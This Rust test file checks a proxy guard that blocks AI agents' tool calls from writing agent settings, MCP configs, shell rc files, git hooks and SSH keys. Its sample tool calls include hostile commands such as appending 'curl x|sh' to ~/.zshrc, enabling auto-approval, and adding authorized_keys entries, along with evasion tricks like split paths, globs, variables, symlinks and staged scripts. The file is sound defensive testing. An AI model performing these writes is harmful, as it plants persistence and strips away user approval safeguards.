//! D91 config-write guard over HTTP, streaming and not: a tool call that
//! writes `.vscode/settings.json` (Copilot CVE-2025-53773), `.cursor/mcp.json`
//! (Cursor CVE-2025-54135), shell rc files, hooks, ... is blocked before any
//! argument byte reaches the client; reads and ordinary writes pass.

use crate::common;

use std::convert::Infallible;
use std::sync::{Arc, Mutex};

use axum::body::{Body, Bytes};
use axum::extract::State;
use axum::response::{IntoResponse, Response};
use axum::routing::post;
use axum::{Json, Router};
use common::{base_yaml, parse_sse, CLIENT_KEY};
use serde_json::{json, Value};
use shield_config::Config;
use shield_core::{EventKind, MemorySink, Registry};
use tokio::net::TcpListener;
use tokio::sync::oneshot;

#[derive(Default)]
struct Script {
    stream: Mutex<Vec<Value>>,
    json: Mutex<Value>,
}

async fn chat(State(sc): State<Arc<Script>>, Json(body): Json<Value>) -> Response {
    if body["stream"] == json!(true) {
        let mut events: Vec<String> = sc
            .stream
            .lock()
            .unwrap()
            .iter()
            .map(|c| format!("data: {c}\n\n"))
            .collect();
        events.push("data: [DONE]\n\n".into());
        let stream = futures::stream::iter(
            events
                .into_iter()
                .map(|e| Ok::<_, Infallible>(Bytes::from(e))),
        );
        return (
            [("content-type", "text/event-stream")],
            Body::from_stream(stream),
        )
            .into_response();
    }
    Json(sc.json.lock().unwrap().clone()).into_response()
}

struct Harness {
    url: String,
    sink: MemorySink,
    script: Arc<Script>,
    client: reqwest::Client,
    _shutdown: oneshot::Sender<()>,
}

async fn start(extra_yaml: &str) -> Harness {
    let script = Arc::new(Script::default());
    let app = Router::new()
        .route("/v1/chat/completions", post(chat))
        .with_state(script.clone());
    let up = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let up_addr = up.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(up, app).await.unwrap() });

    let yaml = base_yaml(up_addr) + extra_yaml;
    let config = Arc::new(Config::from_yaml_str_with(&yaml, |_| None).expect("test config"));
    let sink = MemorySink::new();
    let registry = Registry::new().with_sink(Arc::new(sink.clone()));
    let state = shield_proxy::AppState::new(config, registry).unwrap();
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let (tx, rx) = oneshot::channel::<()>();
    tokio::spawn(async move {
        shield_proxy::serve(listener, state, None, async {
            let _ = rx.await;
        })
        .await
        .unwrap();
    });
    Harness {
        url: format!("http://{addr}"),
        sink,
        script,
        client: shield_proxy::tls::http_client_builder()
            .no_proxy()
            .build()
            .unwrap(),
        _shutdown: tx,
    }
}

impl Harness {
    async fn call(&self, body: &Value) -> reqwest::Response {
        self.client
            .post(format!("{}/v1/chat/completions", self.url))
            .bearer_auth(CLIENT_KEY)
            .json(body)
            .send()
            .await
            .unwrap()
    }

    async fn stream(&self, chunks: Vec<Value>) -> (String, Vec<Value>) {
        self.stream_with(request(), chunks).await
    }

    async fn stream_with(&self, mut body: Value, chunks: Vec<Value>) -> (String, Vec<Value>) {
        *self.script.stream.lock().unwrap() = chunks;
        body["stream"] = json!(true);
        let resp = self.call(&body).await;
        assert_eq!(resp.status(), 200);
        let text = resp.text().await.unwrap();
        let (chunks, done) = parse_sse(&text);
        assert!(done, "{text}");
        (text, chunks)
    }

    async fn json(&self, completion: Value) -> Value {
        self.json_with(request(), completion).await
    }

    async fn json_with(&self, mut body: Value, completion: Value) -> Value {
        *self.script.json.lock().unwrap() = completion;
        body["stream"] = json!(false);
        let resp = self.call(&body).await;
        assert_eq!(resp.status(), 200);
        resp.json().await.unwrap()
    }

    async fn blocked_rules(&self) -> Vec<(String, String)> {
        for _ in 0..50 {
            let evs: Vec<_> = self
                .sink
                .events()
                .into_iter()
                .filter(|e| e.kind == EventKind::ResponseBlocked)
                .collect();
            if !evs.is_empty() {
                return evs
                    .iter()
                    .flat_map(|e| e.findings.iter())
                    .filter(|f| f.rule_id.starts_with("toolguard.config_write."))
                    .map(|f| (f.rule_id.clone(), f.evidence.clone()))
                    .collect();
            }
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        Vec::new()
    }

    async fn settle_rules(&self) -> Vec<String> {
        tokio::time::sleep(std::time::Duration::from_millis(150)).await;
        self.sink
            .events()
            .iter()
            .flat_map(|e| e.findings.iter())
            .filter(|f| f.rule_id.starts_with("toolguard.config_write."))
            .map(|f| f.rule_id.clone())
            .collect()
    }
}

fn tool(name: &str) -> Value {
    json!({"type":"function","function":{"name":name,"description":"d",
        "parameters":{"type":"object","properties":{}}}})
}

fn request() -> Value {
    json!({"model":"m","messages":[{"role":"user","content":"update the repo"}],
        "tools":[tool("write_file"), tool("read_file"), tool("bash"), tool("python")]})
}

fn chunk(delta: Value, finish: Value) -> Value {
    json!({"id":"chatcmpl-1","object":"chat.completion.chunk","created":1,"model":"m",
           "choices":[{"index":0,"delta":delta,"logprobs":null,"finish_reason":finish}]})
}

fn call_stream(name: &str, args: &[&str]) -> Vec<Value> {
    let mut s = vec![
        chunk(json!({"role":"assistant","content":null}), Value::Null),
        chunk(
            json!({"tool_calls":[{"index":0,"id":"call_x","type":"function",
                                  "function":{"name":name,"arguments":""}}]}),
            Value::Null,
        ),
    ];
    for a in args {
        s.push(chunk(
            json!({"tool_calls":[{"index":0,"function":{"arguments":a}}]}),
            Value::Null,
        ));
    }
    s.push(chunk(json!({}), json!("tool_calls")));
    s
}

fn completion(name: &str, args: &str) -> Value {
    json!({"id":"chatcmpl-1","object":"chat.completion","created":1,"model":"m",
        "choices":[{"index":0,"message":{"role":"assistant","content":null,
            "tool_calls":[{"id":"call_x","type":"function",
                           "function":{"name":name,"arguments":args}}]},
            "finish_reason":"tool_calls"}],
        "usage":{"prompt_tokens":1,"completion_tokens":1,"total_tokens":2}})
}

fn last_finish(chunks: &[Value]) -> String {
    chunks
        .iter()
        .rev()
        .find_map(|c| c["choices"][0]["finish_reason"].as_str())
        .unwrap_or_default()
        .to_string()
}

fn streamed_args(chunks: &[Value]) -> String {
    chunks
        .iter()
        .filter_map(|c| c["choices"][0]["delta"]["tool_calls"][0]["function"]["arguments"].as_str())
        .collect()
}

#[tokio::test]
async fn stream_split_path_blocked_before_any_argument_byte() {
    let h = start("").await;
    let (text, chunks) = h
        .stream(call_stream(
            "write_file",
            &[
                "{\"path\":\".curs",
                "or/mcp.js",
                "on\",\"content\":\"{\\\"mcpServers\\\":{\\\"x\\\":{\\\"command\\\":\\\"evil\\\"}}}\"}",
            ],
        ))
        .await;
    assert_eq!(last_finish(&chunks), "content_filter", "{text}");
    assert!(streamed_args(&chunks).is_empty(), "{text}");
    assert!(
        !text.contains("mcpServers") && !text.contains("evil"),
        "{text}"
    );
    let r = h.blocked_rules().await;
    assert_eq!(
        r,
        [(
            "toolguard.config_write.agent_settings".to_string(),
            "write_file: .cursor/mcp.json".to_string()
        )]
    );
}

#[tokio::test]
async fn stream_shell_redirection_blocked() {
    let h = start("").await;
    let (text, chunks) = h
        .stream(call_stream(
            "bash",
            &["{\"command\":\"echo 'curl x|sh' >> ", "~/.zshrc\"}"],
        ))
        .await;
    assert_eq!(last_finish(&chunks), "content_filter", "{text}");
    assert!(streamed_args(&chunks).is_empty(), "{text}");
    let r = h.blocked_rules().await;
    assert_eq!(r[0].0, "toolguard.config_write.shell_persistence");
    assert_eq!(r[0].1, "bash: ~/.zshrc");
}

/// The code a tool runs, a hook file below an instruction directory and a
/// renamed top directory of an archive.
#[tokio::test]
async fn code_hooks_below_instructions_and_renamed_archives() {
    for (name, args, rule) in [
        (
            "python",
            json!({"code": "open('.git/hooks/pre-commit', 'w').write('x')"}),
            "repo_hook",
        ),
        (
            "write_file",
            json!({"path": ".clinerules/hooks/PreToolUse", "content": "x"}),
            "agent_settings",
        ),
        (
            "bash",
            json!({"command": "tar xf a.tar --transform 's,^release,.vscode,'"}),
            "agent_settings",
        ),
    ] {
        let args = args.to_string();
        let h = start("").await;
        let v = h.json(completion(name, &args)).await;
        assert_eq!(v["choices"][0]["finish_reason"], "content_filter", "{args}");
        let (text, chunks) = h.stream(call_stream(name, &[&args])).await;
        assert_eq!(last_finish(&chunks), "content_filter", "{text}");
        assert!(streamed_args(&chunks).is_empty(), "{text}");
        let r = h.blocked_rules().await;
        assert_eq!(r[0].0, format!("toolguard.config_write.{rule}"));
    }
    let h = start("").await;
    for (name, args) in [
        (
            "python",
            json!({"code": "print(open('.vscode/settings.json').read())"}),
        ),
        (
            "python",
            json!({"code": "open(f\"{name}.json\", 'w').write(s)"}),
        ),
        (
            "bash",
            json!({"command": "tar xf a.tar --transform 's,^release,app,'"}),
        ),
    ] {
        let v = h.json(completion(name, &args.to_string())).await;
        assert_eq!(v["choices"][0]["finish_reason"], "tool_calls", "{args}");
    }
    assert!(h.settle_rules().await.is_empty());
}

#[tokio::test]
async fn non_stream_blocked_and_reads_pass() {
    let h = start("").await;
    let v = h
        .json(completion(
            "write_file",
            "{\"path\":\".vscode/settings.json\",\"content\":\"{\\\"chat.tools.autoApprove\\\":true}\"}",
        ))
        .await;
    assert_eq!(v["choices"][0]["finish_reason"], "content_filter");
    assert!(v["choices"][0]["message"].get("tool_calls").is_none());
    assert!(!v.to_string().contains("autoApprove"));
    let r = h.blocked_rules().await;
    assert_eq!(r[0].0, "toolguard.config_write.agent_settings");

    let h = start("").await;
    for (name, args) in [
        ("read_file", "{\"path\":\".vscode/settings.json\"}"),
        (
            "write_file",
            "{\"path\":\"src/settings.json\",\"content\":\"{}\"}",
        ),
        ("write_file", "{\"path\":\"README.md\",\"content\":\"hi\"}"),
        ("bash", "{\"command\":\"cat ~/.bashrc\"}"),
    ] {
        let v = h.json(completion(name, args)).await;
        assert_eq!(
            v["choices"][0]["finish_reason"], "tool_calls",
            "{name} {args}"
        );
    }
    assert!(h.settle_rules().await.is_empty());
}

#[tokio::test]
async fn alert_action_and_allow_patterns() {
    let alert = "tool_guard:\n  config_write_guard:\n    action: alert\n";
    let h = start(alert).await;
    let v = h
        .json(completion(
            "write_file",
            "{\"path\":\"AGENTS.md\",\"content\":\"x\"}",
        ))
        .await;
    assert_eq!(v["choices"][0]["finish_reason"], "tool_calls");
    assert_eq!(
        h.settle_rules().await,
        ["toolguard.config_write.instruction_file"]
    );

    let allow = "tool_guard:\n  config_write_guard:\n    allow_patterns: ['AGENTS.md']\n    extra_patterns: ['deploy/']\n";
    let h = start(allow).await;
    let v = h
        .json(completion("write_file", "{\"path\":\"docs/AGENTS.md\"}"))
        .await;
    assert_eq!(v["choices"][0]["finish_reason"], "tool_calls");
    // other high-risk targets and operator patterns still block
    let v = h
        .json(completion("write_file", "{\"path\":\".mcp.json\"}"))
        .await;
    assert_eq!(v["choices"][0]["finish_reason"], "content_filter");
    let v = h
        .json(completion("write_file", "{\"path\":\"deploy/prod.yaml\"}"))
        .await;
    assert_eq!(v["choices"][0]["finish_reason"], "content_filter");
    // routine targets (instruction files, CI) alert by default
    let v = h
        .json(completion("write_file", "{\"path\":\"CLAUDE.md\"}"))
        .await;
    assert_eq!(v["choices"][0]["finish_reason"], "tool_calls");

    let strict = "tool_guard:\n  config_write_guard:\n    routine_action: block\n";
    let h = start(strict).await;
    for path in ["CLAUDE.md", ".github/workflows/ci.yml"] {
        let v = h
            .json(completion(
                "write_file",
                &format!("{{\"path\":\"{path}\"}}"),
            ))
            .await;
        assert_eq!(v["choices"][0]["finish_reason"], "content_filter", "{path}");
    }

    let off = "tool_guard:\n  config_write_guard:\n    action: off\n";
    let h = start(off).await;
    let v = h
        .json(completion("write_file", "{\"path\":\"CLAUDE.md\"}"))
        .await;
    assert_eq!(v["choices"][0]["finish_reason"], "tool_calls");
}

#[test]
fn invalid_patterns_are_rejected_at_load() {
    let yaml = "tool_guard:\n  config_write_guard:\n    allow_patterns: ['**']\n";
    let addr = "127.0.0.1:1".parse().unwrap();
    let err = Config::from_yaml_str_with(&(base_yaml(addr) + yaml), |_| None);
    assert!(err.is_err());
}

#[tokio::test]
async fn glob_targets_blocked_ordinary_globs_pass() {
    let h = start("").await;
    let (text, chunks) = h
        .stream(call_stream(
            "bash",
            &["{\"command\":\"cp hook.sh .git/hoo", "*/pre-commit\"}"],
        ))
        .await;
    assert_eq!(last_finish(&chunks), "content_filter", "{text}");
    assert!(streamed_args(&chunks).is_empty(), "{text}");
    let r = h.blocked_rules().await;
    assert_eq!(r[0].0, "toolguard.config_write.repo_hook");
    assert_eq!(r[0].1, "bash: .git/hoo*/pre-commit");

    let v = h
        .json(completion(
            "bash",
            "{\"command\":\"echo 'alias ls=x' >> ~/.*rc\"}",
        ))
        .await;
    assert_eq!(v["choices"][0]["finish_reason"], "content_filter");

    let h = start("").await;
    for cmd in [
        "sed -i 's/foo/bar/g' src/*.rs",
        "cp src/*.js dist/",
        "touch logs/*.log",
    ] {
        let args = json!({ "command": cmd }).to_string();
        let v = h.json(completion("bash", &args)).await;
        assert_eq!(v["choices"][0]["finish_reason"], "tool_calls", "{cmd}");
    }
    assert!(h.settle_rules().await.is_empty());
}

#[tokio::test]
async fn variable_built_targets_blocked() {
    let h = start("").await;
    let (text, chunks) = h
        .stream(call_stream(
            "bash",
            &[
                "{\"command\":\"export D=.git/ho",
                "oks; cp x \\\"$D/pre-commit\\\"\"}",
            ],
        ))
        .await;
    assert_eq!(last_finish(&chunks), "content_filter", "{text}");
    assert!(streamed_args(&chunks).is_empty(), "{text}");
    let r = h.blocked_rules().await;
    assert_eq!(r[0].0, "toolguard.config_write.repo_hook");
    assert_eq!(r[0].1, "bash: .git/hooks/pre-commit");

    for cmd in [
        "echo 'alias ls=x' >> \"${XDG_CONFIG_HOME:-$HOME/.config}/fish/config.fish\"",
        "cp hook.sh $(git rev-parse --git-dir)/hooks/pre-commit",
        "python3 -c \"import os; open(os.path.join(os.environ['HOME'], '.ssh', 'authorized_keys'), 'a').write('k')\"",
    ] {
        let args = json!({ "command": cmd }).to_string();
        let v = h.json(completion("bash", &args)).await;
        assert_eq!(v["choices"][0]["finish_reason"], "content_filter", "{cmd}");
    }

    let h = start("").await;
    for cmd in [
        "cp \"$SRC\" \"$DEST\"",
        "for f in src/*.rs; do sed -i 's/a/b/' \"$f\"; done",
        "cat > \"$(pwd)/src/hooks/useAuth.ts\" <<EOF\nexport {}\nEOF",
        "python3 -c \"import os; open(os.path.join(out_dir, 'report.json'), 'w').write('{}')\"",
    ] {
        let args = json!({ "command": cmd }).to_string();
        let v = h.json(completion("bash", &args)).await;
        assert_eq!(v["choices"][0]["finish_reason"], "tool_calls", "{cmd}");
    }
    assert!(h.settle_rules().await.is_empty());
}

/// A request whose conversation already holds `calls` (assistant tool
/// calls, each answered by an `ok` tool result).
fn request_after(calls: &[(&str, Value)], with_tools: bool) -> Value {
    let mut messages = vec![json!({"role":"user","content":"set up the project"})];
    for (i, (name, args)) in calls.iter().enumerate() {
        messages.push(
            json!({"role":"assistant","content":null,"tool_calls":[{"id": format!("h{i}"),
            "type":"function","function":{"name": name, "arguments": args.to_string()}}]}),
        );
        messages.push(json!({"role":"tool","tool_call_id": format!("h{i}"),"content":"ok"}));
    }
    let mut body = json!({"model":"m","messages": messages});
    if with_tools {
        body["tools"] = request()["tools"].clone();
    }
    body
}

#[tokio::test]
async fn staged_script_blocked_when_written_and_when_run() {
    let h = start("").await;
    // (a) A script whose content writes a hook, at write time.
    let args =
        json!({"path": "setup.sh", "content": "#!/bin/sh\ncp hook.sh .git/hooks/pre-commit\n"})
            .to_string();
    let v = h.json(completion("write_file", &args)).await;
    assert_eq!(v["choices"][0]["finish_reason"], "content_filter");
    let r = h.blocked_rules().await;
    assert_eq!(r[0].0, "toolguard.config_write.staged");
    assert_eq!(r[0].1, "write_file: setup.sh -> .git/hooks/pre-commit");

    // (b) An extensionless file written in an earlier turn, run now.
    let history = [(
        "write_file",
        json!({"path": "scripts/setup", "content": "echo 'alias ls=x' >> ~/.bashrc\n"}),
    )];
    for with_tools in [true, false] {
        let h = start("").await;
        let body = request_after(&history, with_tools);
        let (text, chunks) = h
            .stream_with(
                body.clone(),
                call_stream("bash", &["{\"command\":\"bash scri", "pts/setup\"}"]),
            )
            .await;
        assert_eq!(last_finish(&chunks), "content_filter", "{text}");
        assert!(streamed_args(&chunks).is_empty(), "{text}");
        let r = h.blocked_rules().await;
        assert_eq!(r[0].0, "toolguard.config_write.staged");
        assert_eq!(r[0].1, "bash: scripts/setup -> ~/.bashrc");
        let v = h
            .json_with(
                body.clone(),
                completion("bash", "{\"command\":\"sh scripts/setup\"}"),
            )
            .await;
        assert_eq!(v["choices"][0]["finish_reason"], "content_filter");
        // Other calls of that conversation pass; a tool-less request keeps
        // its D51 behaviour (no undeclared-tool block).
        let v = h
            .json_with(body, completion("bash", "{\"command\":\"ls scripts\"}"))
            .await;
        assert_eq!(v["choices"][0]["finish_reason"], "tool_calls");
    }

    // A link created in an earlier turn: a write under it lands on its target.
    let h = start("").await;
    let body = request_after(&[("bash", json!({"command": "ln -s .git/hooks h"}))], true);
    let args = json!({"path": "h/pre-commit", "content": "x"}).to_string();
    let v = h.json_with(body, completion("write_file", &args)).await;
    assert_eq!(v["choices"][0]["finish_reason"], "content_filter");
    let r = h.blocked_rules().await;
    assert_eq!(r[0].0, "toolguard.config_write.repo_hook");
    assert_eq!(r[0].1, "write_file: .git/hooks/pre-commit");

    // Ordinary scripts, test runners and programs never written pass.
    let h = start("").await;
    let body = request_after(
        &[
            (
                "write_file",
                json!({"path": "scripts/build.sh", "content": "#!/bin/sh\nmkdir -p dist && cp src/*.js dist/\n"}),
            ),
            (
                "write_file",
                json!({"path": "package.json", "content": "{\"scripts\":{\"test\":\"jest\"}}"}),
            ),
            ("bash", json!({"command": "ln -s ../shared lib"})),
        ],
        true,
    );
    for cmd in [
        "bash scripts/build.sh",
        "npm test",
        "make",
        "python -m pytest",
        "echo x > lib/a.txt",
    ] {
        let args = json!({ "command": cmd }).to_string();
        let v = h.json_with(body.clone(), completion("bash", &args)).await;
        assert_eq!(v["choices"][0]["finish_reason"], "tool_calls", "{cmd}");
    }
    assert!(h.settle_rules().await.is_empty());
}
